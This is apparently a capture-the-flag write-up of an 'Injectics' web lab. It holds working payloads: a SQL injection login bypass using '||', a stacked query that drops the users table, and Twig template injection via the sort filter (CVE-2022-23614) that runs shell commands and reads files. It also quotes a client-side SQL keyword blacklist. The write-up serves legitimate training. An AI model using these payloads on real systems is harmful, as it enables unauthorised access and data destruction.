## Scenario

> Can you utilise your web pen-testing skills to safeguard the event from any injection attack?

Access via: `10.114.131.178`

## Initial Reconnaissance

I started with a full TCP port scan across every port, to make sure nothing was hiding above the common range.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap 10.114.131.178 -p- -T4
[sudo] password for —REDACTED—:
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-03 20:49 +0200
Nmap scan report for 10.114.131.178
Host is up (0.035s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 19.01 seconds
```

Only two ports came back open, SSH on 22 and HTTP on 80, so I followed up with a version and script scan against just those.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap 10.114.131.178 -p22,80 -sV -sC
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-03 20:49 +0200
Nmap scan report for 10.114.131.178
Host is up (0.035s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 37:33:cd:74:5b:c9:b7:02:6b:7d:a1:4e:bb:aa:12:79 (RSA)
|   256 90:65:91:f8:3d:1a:cc:b8:17:ac:9a:b9:1c:53:8a:80 (ECDSA)
|_  256 89:58:06:81:59:95:67:00:3f:76:8a:76:a9:c9:65:18 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
|_http-title: Injectics Leaderboard
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.79 seconds
```

Port 22 was running OpenSSH 8.2p1 on Ubuntu, and port 80 was running Apache 2.4.41, with the page titled "Injectics Leaderboard" and the `PHPSESSID` cookie missing its `httponly` flag.

## Source Review and the Mail Log

I opened the site in the browser and had a look at the leaderboard homepage.

![The Injectics homepage showing the leaderboard and a Login link in the nav bar.](./img/injectics-homepage-leaderboard.png)

Viewing the page source turned up a comment at the very bottom naming the developer and pointing at a log file:

```html
<!-- Website developed by John Tim - dev@injectics.thm-->

<!-- Mails are stored in mail.log file-->
    <!-- Bootstrap JS and dependencies -->
```

That gave me the developer's email and a direct pointer to `mail.log`, so I checked it next.

```text
From: dev@injectics.thm
To: superadmin@injectics.thm
Subject: Update before holidays

Hey,

Before heading off on holidays, I wanted to update you on the latest changes to the website. I have implemented several enhancements and enabled a special service called Injectics. This service continuously monitors the database to ensure it remains in a stable state.

To add an extra layer of safety, I have configured the service to automatically insert default credentials into the `users` table if it is ever deleted or becomes corrupted. This ensures that we always have a way to access the system and perform necessary maintenance. I have scheduled the service to run every minute.

Here are the default credentials that will be added:

| Email                     | Password 	              |
|---------------------------|--------------------------|
| superadmin@injectics.thm  | superSecurePasswd101     |
| dev@injectics.thm         | devPasswd123             |

Please let me know if there are any further updates or changes needed.

Best regards,
Dev Team

dev@injectics.thm
```

This explained a lot in one go: a service, later known to me as Injectics, watches the `users` table, and reseeds it with these two fixed accounts whenever it's deleted or corrupted. It also handed me both the dev and superadmin credentials outright.

## Testing the Leaked Credentials

The only part of the site that did anything interactive was the "Login" link in the nav bar, which took me to `login.php`. I tried `dev@injectics.thm` with `devPasswd123` there, and separately tried the superadmin pair from the mail log too, on the chance the same form would accept either account.

![The login form rejecting the dev credentials with an "Invalid email or password" error.](./img/injectics-login-dev-creds-rejected.png)

Neither pair worked. That wasn't too surprising, since this wasn't going to be as simple as the leaked creds just working outright.

The same page also had a second button, "Login as Admin", which led to a separate page entirely, `adminLogin007.php`, a dedicated restricted-area login distinct from the regular one. I tried the credentials there too, but no luck either. 

![The adminLogin007.php restricted-area login page showing an invalid credentials error.](./img/injectics-admin-login-creds-rejected.png)

I went back to `login.php`'s own source, which had a script reference at the very bottom:

```html
</div>
</footer>

</body>
<script type="text/javascript" src="script.js"></script>
</html>
```

## The Login Script and Its Blacklist

`script.js` turned out to hold the client-side logic behind the login form:

```javascript
$("#login-form").on("submit", function(e) {
    e.preventDefault();
    var username = $("#email").val();
    var password = $("#pwd").val();

    const invalidKeywords = ['or', 'and', 'union', 'select', '"', "'"];
        for (let keyword of invalidKeywords) {
            if (username.includes(keyword)) {
                alert('Invalid keywords detected');
                return false;
            }
        }

    $.ajax({
        url: 'functions.php',
        type: 'POST',
        data: {
            username: username,
            password: password,
            function: "login"
        },
        dataType: 'json',
        success: function(data) {
        if (data.status == "success") {
            if (data.auth_type == 0){
                window.location = 'dashboard.php';
            }else{
                window.location = 'dashboard.php';
            }
        } else {
            $("#messagess").html('<div class="alert alert-danger" role="alert">' + data.message + '</div>');
        }
    }
    });
});
```

The script blocks the username field client-side if it contains `or`, `and`, `union`, `select`, a double quote, or a single quote, and otherwise posts the credentials and a `function: "login"` field to `functions.php`, redirecting to `dashboard.php` on success regardless of the `auth_type` value.

Since the check only ran in the browser and `username.includes()` is case-sensitive, it seemed like it should theoretically be possible to just capitalise the blacklisted keywords to slip past it. The single quote wasn't really a worry either: the first one typed would just close off the username value rather than matching the blacklist as a literal character.

I sent a normal login attempt and caught it in Burp to see the raw request going to `functions.php`.

![A Burp request to /functions.php carrying the login form's username, password and function parameters.](./img/injectics-burp-login-request.png)

## SQL Injection on the Login

With the request in Burp, I sent it to Repeater and tried an authentication-bypass payload in the username field:

```http
username=' OR 1=1#&password=test&function=login
```

```json
{"status":"error","message":"Invalid email or password"}
```

That didn't work. My first thought was that the blacklist would only be enforced client-side and in lowercase, so an uppercase `OR` should slip past whatever server-side filtering existed too, but the response coming back unchanged showed that guess was wrong, without anything in the response explaining why.

![Burp Repeater showing the uppercase OR payload returning an invalid email or password error.](./img/injectics-burp-sqli-uppercase-or-failed.png)

I tried `||` instead of `OR`, since it does the same logical job:

```http
username=' || 1=1#&password=test&function=login
```

```json
{"status":"success","message":"Login successful","is_admin":"true","first_name":"dev","last_name":"dev","redirect_link":"dashboard.php?isadmin=false"}
```

![Burp Repeater showing the || payload returning a successful login as dev.](./img/injectics-burp-sqli-pipe-success.png)

That worked, logging in as `dev`. I forwarded the request through the proxy and landed on `dashboard.php`.

![The dashboard after logging in as dev, with an Edit button on each leaderboard row.](./img/injectics-dev-dashboard.png)

## Dropping the Users Table

There wasn't anything of note in the dashboard's source, and the only interactive element was the "Edit" button on each leaderboard row. With the mail from earlier saying the Injectics service reseeds the `users` table with default credentials whenever it's deleted or corrupted, dropping that table looked like the way back in with a known password.

I opened the edit form for one of the rows and put the payload in the Bronze field:

![The Edit Leaderboard Entry form with a DROP TABLE users payload in the Bronze field.](./img/injectics-drop-table-payload.png)

The payload closes out the original update statement, then stacks a second one that drops the `users` table outright.

I clicked Update, and the dashboard came back with a message instead of the leaderboard.

![A dashboard message saying a table was deleted and the InjecticsService is restoring it.](./img/injectics-service-restoring-message.png)

### Question — What is the flag value after logging into the admin panel?

I waited for the Injectics service to reseed the table and went to `adminLogin007.php`, logging in with the superadmin credentials from the mail log.

![The admin login page filled in with the superadmin email and a masked password.](./img/injectics-admin-login-superadmin.png)

That logged me straight in as the superadmin account, and the dashboard printed the flag above the leaderboard table.

![The admin dashboard welcoming admin, with the flag shown above the leaderboard.](./img/injectics-admin-dashboard-flag.png)

**Answer:** `—REDACTED—`

## Finding the Twig Vulnerability

With the admin flag in hand, I went straight for the `flags` folder the second question mentioned, but hit a wall:

![A 403 Forbidden page when browsing directly to the /flags/ folder.](./img/injectics-flags-folder-forbidden.png)

The folder existed but wasn't browsable directly. I ran a directory and file brute-force to see what else was on the server.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ dirsearch -u 'http://10.114.131.178'

  _|. _ _  _  _  _ _|_    v0.4.4
 (_||| _) (/_(_|| (_| )

Extensions: php, asp, aspx, jsp, html, htm | HTTP method: GET | Threads: 25 | Wordlist size: 12295

Target: http://10.114.131.178/

[21:43:25] Scanning:
[21:43:28] 403 -   279B - /.php
[21:43:35] 200 -    9KB - /composer.lock
[21:43:35] 200 -    48B - /composer.json
[21:43:36] 301 -   314B - /css  ->  http://10.114.131.178/css/
[21:43:36] 302 -     0B - /dashboard.php  ->  dashboard.php
[21:43:37] 301 -   316B - /flags  ->  http://10.114.131.178/flags/
[21:43:38] 200 -    6KB - /index.php
[21:43:38] 200 -    6KB - /index.php/login/
[21:43:39] 301 -   321B - /javascript  ->  http://10.114.131.178/javascript/
[21:43:39] 301 -   313B - /js  ->  http://10.114.131.178/js/
[21:43:39] 403 -   279B - /js/
[21:43:39] 200 -    5KB - /login.php
[21:43:39] 302 -     0B - /logout.php  ->  index.php
[21:43:39] 200 -    1KB - /mail.log
[21:43:41] 301 -   321B - /phpmyadmin  ->  http://10.114.131.178/phpmyadmin/
[21:43:42] 200 -   15KB - /phpmyadmin/doc/html/index.html
[21:43:42] 200 -   14KB - /phpmyadmin/
[21:43:42] 200 -   14KB - /phpmyadmin/index.php
[21:43:43] 403 -   279B - /server-status/
[21:43:43] 403 -   279B - /server-status
[21:43:45] 403 -   279B - /vendor/
[21:43:45] 200 -     0B - /vendor/autoload.php
[21:43:45] 200 -     0B - /vendor/composer/autoload_classmap.php
[21:43:45] 200 -     0B - /vendor/composer/autoload_files.php
[21:43:45] 200 -     0B - /vendor/composer/autoload_namespaces.php
[21:43:45] 200 -     0B - /vendor/composer/autoload_psr4.php
[21:43:45] 200 -    1KB - /vendor/composer/LICENSE
[21:43:45] 200 -     0B - /vendor/composer/ClassLoader.php
[21:43:45] 200 -     0B - /vendor/composer/autoload_real.php
[21:43:45] 200 -     0B - /vendor/composer/autoload_static.php
[21:43:45] 200 -   12KB - /vendor/composer/installed.json
```

The `vendor/` directory gave away that this was a Composer-managed PHP project, so `composer.json` was worth a look.

![composer.json showing a dependency on twig/twig version 2.14.0.](./img/injectics-composer-json-twig.png)

That pinned the templating engine down to Twig 2.14.0, so I searched for known vulnerabilities in that version and found CVE-2022-23614, a sandbox bypass in Twig's `sort` filter leading to remote code execution.

![Search results for twig 2.14.0 vulnerability listing CVE-2022-23614.](./img/injectics-twig-vulnerability-search.png)

I did some more research and identified it specifically to be server-side template injection—I hadn't worked with SSTI directly before, so I [read up](https://medium.com/@laibakashif0011/web-security-series-19-exploiting-hidden-server-side-template-injection-ssti-468de871c394) on what it actually was and how it gets exploited before trying anything.

## Confirming SSTI

The site's "Update Profile" form, reached from the dashboard, had First Name and Last Name fields, which looked like a reasonable place for user input to end up inside a template. I put `{{7*7}}` in the First Name field as a test.

![The Update Profile form with {{7*7}} entered in the First Name field.](./img/injectics-ssti-test-payload.png)

![The page greeting rendering Welcome, 49! after the template test.](./img/injectics-ssti-test-result.png)

7 times 7 coming back as 49, instead of the literal text `{{7*7}}`, confirmed the field was being rendered through Twig rather than just stored and displayed as-is.

## Working Towards Code Execution

I pulled up [PayloadsAllTheThings' Twig section for SSTI](https://swisskyrepo.github.io/PayloadsAllTheThings/Server%20Side%20Template%20Injection/PHP/#twig-arbitrary-file-reading) and started working through them one at a time. Many of them came back with the error message: 

![A Twig error saying the callable passed to the map filter must be a Closure in sandbox mode.](./img/injectics-twig-sandbox-error.png)

I then tried the following:

```twig
{{['id',1]|sort('system')|join}}
```

**Breakdown:**

- `['id', 1]` is a two-element array
- `sort('system')` sorts the array, using PHP's `system` function as the comparison callback
- `join` concatenates the sorted array back into a single string

This one didn't error, but rendered as `id1`, just the array's own values joined together, with no sign that `system` had actually run as anything other than a comparator.

![The page greeting rendering Welcome, id1! after the sort filter payload.](./img/injectics-sort-id-result.png)

I continued working down the list, but nothing was working. 

## The Sort-Based Sandbox Bypass

Rather than keep guessing, I went looking for a public proof-of-concept for CVE-2022-23614 specifically and found one on [GitHub](https://github.com/davwwwx/CVE-2022-23614), documenting the vulnerability as a sandbox bypass in the `sort` filter: Twig was passing a user-supplied function name straight through as the comparison callback to PHP's `uasort`, giving arbitrary code execution. The PoC's suggested payload was:

```twig
{{ ['id','']|sort('system') }}
```

**Breakdown:**

- `['id', '']` is a two-element array, an empty string alongside the command
- `sort('system')` sorts the array using PHP's `system` function as the comparator

The payload is built around `sort` ending up calling `system()` as part of sorting the array.

![The First Name field containing the sort('system') payload.](./img/injectics-sort-system-payload.png)

![The page greeting rendering Welcome, Array! after the system payload.](./img/injectics-sort-system-result.png)

Still no execution, just the array being cast to the literal string `Array` by the template. At this point I was stuck.

Reading further into what `sort('system')` actually does cleared up why: when `sort` gets a string, Twig hands it to PHP's `uasort()` as the comparison callback, and `uasort()` always calls that callback with two of the array's values while it decides their order. My best guess was that `system()`'s second parameter is declared by reference, which can't be satisfied when it's called this way instead of written literally in code, so the call fails silently without the command ever running. I didn't confirm that in isolation, since trying a different function was the quicker way to find out whether it mattered.

I swapped `system` for `passthru` in the same payload.

![The First Name field containing the sort('passthru') payload.](./img/injectics-sort-passthru-payload.png)

![The page greeting showing the id command output for www-data.](./img/injectics-passthru-id-output.png)

That worked, running `id` as `www-data` and confirming code execution. I looked up `passthru` afterwards to understand why it had worked where `system` hadn't. As far as I could tell, `passthru` runs an external command and streams its raw output straight to standard output, rather than returning it as a string, and it doesn't rely on a by-reference parameter the way `system` does, so it isn't affected by the same invocation problem. 

### Question — What is the content of the hidden text file in the flags folder?

With working execution, I searched the filesystem for the flag file mentioned in the question.

```twig
{{ ['find -type f -name "*.txt" 2>/dev/null','']| sort('passthru')|join }}
```

![The page greeting showing the find command listing a single .txt file in the flags folder.](./img/injectics-find-txt-output.png)

That turned up a single file, so I read it directly.

![The First Name field containing a passthru payload that cats the file in the flags folder.](./img/injectics-cat-flag-payload.png)

![The page greeting showing the contents of the flag file.](./img/injectics-cat-flag-output.png)

**Answer:** `—REDACTED—`